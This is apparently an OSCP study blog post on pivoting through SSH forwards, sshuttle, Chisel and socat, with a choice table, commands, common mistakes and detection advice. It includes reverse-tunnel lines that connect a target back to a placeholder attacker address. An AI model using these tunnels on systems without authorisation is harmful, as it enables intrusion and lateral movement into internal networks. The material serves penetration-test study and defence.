---
lang: en
title: "Port forwarding with SSH, Chisel and socat"
date: 2026-12-27 09:10:00 +0100
categories: [OSCP Notes, Pivoting]
tags: [oscp, pivoting, ssh, chisel, socat]
description: "Which forward to choose for a local service, a Unix socket or a whole network, and how to check that it works."
---

## When to use this

A service exists but you cannot reach it: it listens on `127.0.0.1`, on a Unix socket, or on a network behind another host. For access to a whole network with many tools, see [Ligolo-ng](/posts/pivoting-with-ligolo-ng/); for one service, a forward is quicker.

First, find what is listening locally. The second command shows Unix sockets, which are often forgotten:

```bash
ss -tlnp
ss -xlp
```

## Which one to choose

| You have | You want | Use |
|---|---|---|
| SSH access | one port | `ssh -L` |
| SSH access | a Unix socket | `ssh -L port:/path` |
| SSH access | a whole network | `ssh -D`, or `sshuttle` |
| SSH access | the target to reach your machine | `ssh -R` |
| A shell, and only HTTP gets out | a port or a network | Chisel |
| A shell | a simple relay | socat |

## Quick commands

**Local forward**: bring a remote service to your machine. The destination is resolved from the SSH server:

```bash
ssh -f -N -o ExitOnForwardFailure=yes -L 8080:127.0.0.1:8080 user@target
ssh -f -N -o ExitOnForwardFailure=yes -L 3306:10.10.20.5:3306 user@pivot
```

**To a Unix socket**, with a path instead of a host and a port:

```bash
ssh -f -N -o ExitOnForwardFailure=yes -L 127.0.0.1:5432:/var/run/postgresql/.s.PGSQL.5432 user@target
psql -h 127.0.0.1 -p 5432 -U postgres
```

**Remote forward**: make a port of your machine available on the target:

```bash
ssh -N -R 4444:127.0.0.1:4444 user@target
```

**Dynamic forward**: a SOCKS proxy to a whole network:

```bash
ssh -f -N -D 1080 user@pivot
proxychains -q nmap -sT -Pn -n -p 22,80,445 10.10.20.5
```

**sshuttle**: the same result without `proxychains`, if Python is on the pivot:

```bash
sshuttle -r user@pivot 10.10.20.0/24
```

**Chisel**: the server on your machine, then one of the two clients on the target:

```bash
./chisel server --reverse -p 8000
```

```bash
./chisel client <ATTACKER_IP>:8000 R:5432:127.0.0.1:5432
./chisel client <ATTACKER_IP>:8000 R:socks
```

**socat**: relay a port, or expose a socket over TCP:

```bash
socat TCP-LISTEN:9000,fork,reuseaddr TCP:10.10.20.5:80
socat TCP-LISTEN:5432,bind=127.0.0.1,fork,reuseaddr UNIX-CONNECT:/var/run/postgresql/.s.PGSQL.5432
```

## How it works

SSH negotiates forwarding separately from the shell. With `-N`, no command is requested, so an account whose shell is `/usr/sbin/nologin` can often still open a tunnel, unless the server forbids it. Such an account is therefore not harmless.

Always check the tunnel before blaming the service:

```bash
ss -tlnp | grep 8080
curl -I http://127.0.0.1:8080
```

## Common mistakes

- **No `ExitOnForwardFailure=yes`.** If the port is already used, SSH stays connected with no tunnel, and you test an empty port.
- **A SYN scan or a ping through SOCKS.** Only full TCP connections go through: use `-sT -Pn`.
- **Expecting `-R` to listen on every interface.** By default it listens only on the target's localhost, until `GatewayPorts` is enabled on the server.
- **Binding a relay to `0.0.0.0` without need.** You expose an internal service to everyone who can reach the host.

## Detection and mitigation

- In `sshd_config`, set `AllowTcpForwarding no` and `AllowStreamLocalForwarding no` for accounts that do not need them. A `nologin` shell is not enough.
- Protect local services with authentication: `127.0.0.1` is not a security boundary once an account is compromised.
- Watch for `ssh` processes started with `-L`, `-R` or `-D`, and for new listening ports on servers.
- Inspect outbound HTTP: Chisel uses a long-lived WebSocket connection.

## References

- [ssh(1) manual](https://man.openbsd.org/ssh)
- [Chisel](https://github.com/jpillora/chisel)
- [sshuttle](https://github.com/sshuttle/sshuttle)
